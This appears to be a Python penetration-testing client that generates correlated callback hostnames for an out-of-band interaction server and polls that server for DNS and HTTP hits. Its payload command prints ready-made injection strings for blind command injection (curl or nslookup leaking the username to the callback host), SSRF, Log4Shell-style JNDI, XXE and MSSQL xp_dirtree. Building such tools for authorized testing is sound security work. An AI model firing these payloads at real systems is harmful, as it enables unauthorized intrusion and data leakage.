#!/usr/bin/env python3
"""
OOB Collaborator client — generate correlated payloads and poll for hits.

Examples
--------
# Generate a unique payload hostname and show ready-to-paste payloads:
./oob_client.py payload --domain oob.example.com

# Continuously poll the server's API and print interactions as they arrive:
./oob_client.py poll --api http://1.2.3.4:8000 --token "$OOB_TOKEN"

# Poll but only show hits matching a correlation id you issued:
./oob_client.py poll --api http://1.2.3.4:8000 --token "$OOB_TOKEN" --match a1b2c3d4

Standard library only.
"""

from __future__ import annotations

import argparse
import json
import secrets
import sys
import time
import urllib.request
import urllib.error


def gen_id(n: int = 8) -> str:
    """Short, DNS-safe, lowercase correlation id."""
    alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"
    return "".join(secrets.choice(alphabet) for _ in range(n))


def cmd_payload(args: argparse.Namespace) -> int:
    cid = args.id or gen_id()
    host = f"{cid}.{args.domain}"
    print(f"correlation id : {cid}")
    print(f"hostname       : {host}\n")
    print("Ready-to-use payloads:")
    print(f"  DNS / nslookup   : nslookup {host}")
    print(f"  HTTP             : http://{host}/")
    print(f"  HTTPS            : https://{host}/")
    print(f"  curl             : curl http://{host}/{cid}")
    print(f"  Blind RCE (nix)  : ;curl http://{host}/$(whoami); nslookup `whoami`.{host}")
    print(f"  Blind RCE (win)  : & nslookup %USERNAME%.{host}")
    print(f"  SSRF param       : url=http://{host}/")
    print(f"  Log4Shell-style  : ${{jndi:ldap://{host}/x}}   (test only, authorized targets)")
    print(f"  XXE (OOB)        : <!ENTITY x SYSTEM \"http://{host}/xxe\">")
    print(f"  Blind SQLi(MSSQL): '; exec master..xp_dirtree '\\\\{host}\\x';--")
    print(f"\nThen poll:  oob_client.py poll --api <API_URL> --token <TOKEN> --match {cid}")
    return 0


def _get(url: str, token: str, timeout: float = 30.0) -> dict:
    req = urllib.request.Request(url, headers={"Authorization": f"Bearer {token}"})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return json.loads(resp.read().decode("utf-8"))


def cmd_poll(args: argparse.Namespace) -> int:
    api = args.api.rstrip("/")
    cursor = args.since
    print(f"[*] polling {api}/poll every {args.interval}s (Ctrl-C to stop)")
    try:
        while True:
            try:
                data = _get(f"{api}/poll?since={cursor}", args.token, timeout=args.interval + 10)
            except urllib.error.HTTPError as exc:
                print(f"[!] HTTP {exc.code}: {exc.read().decode('utf-8', 'replace')}", file=sys.stderr)
                if exc.code == 401:
                    return 1
                time.sleep(args.interval)
                continue
            except urllib.error.URLError as exc:
                print(f"[!] connection error: {exc.reason}", file=sys.stderr)
                time.sleep(args.interval)
                continue

            cursor = data.get("cursor", cursor)
            for it in data.get("interactions", []):
                if args.match and it.get("correlation") != args.match:
                    continue
                _print_interaction(it, verbose=args.verbose)

            if args.once:
                return 0
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n[+] stopped")
        return 0


def _print_interaction(it: dict, verbose: bool) -> None:
    d = it.get("detail", {})
    corr = it.get("correlation") or "-"
    line = f"[{it['ts']}] #{it['id']} {it['type'].upper():5} {it['remote_addr']:<15} {corr}"
    if it["type"] == "dns":
        line += f"  {d.get('qtype','')} {d.get('query','')}"
    else:
        line += f"  {d.get('method','')} {d.get('host','')}{d.get('path','')}"
    print(line)
    if verbose:
        print(json.dumps(d, indent=2))


def main() -> int:
    p = argparse.ArgumentParser(description="OOB Collaborator client")
    sub = p.add_subparsers(dest="cmd", required=True)

    pp = sub.add_parser("payload", help="generate a correlated payload hostname")
    pp.add_argument("--domain", required=True)
    pp.add_argument("--id", help="use a specific correlation id instead of random")
    pp.set_defaults(func=cmd_payload)

    po = sub.add_parser("poll", help="poll the server API for interactions")
    po.add_argument("--api", required=True, help="API base URL, e.g. http://1.2.3.4:8000")
    po.add_argument("--token", required=True)
    po.add_argument("--match", help="only show hits with this correlation id")
    po.add_argument("--since", type=int, default=0, help="start cursor")
    po.add_argument("--interval", type=float, default=5.0)
    po.add_argument("--once", action="store_true", help="poll once and exit")
    po.add_argument("--verbose", action="store_true", help="dump full interaction detail")
    po.set_defaults(func=cmd_poll)

    args = p.parse_args()
    return args.func(args)


if __name__ == "__main__":
    raise SystemExit(main())
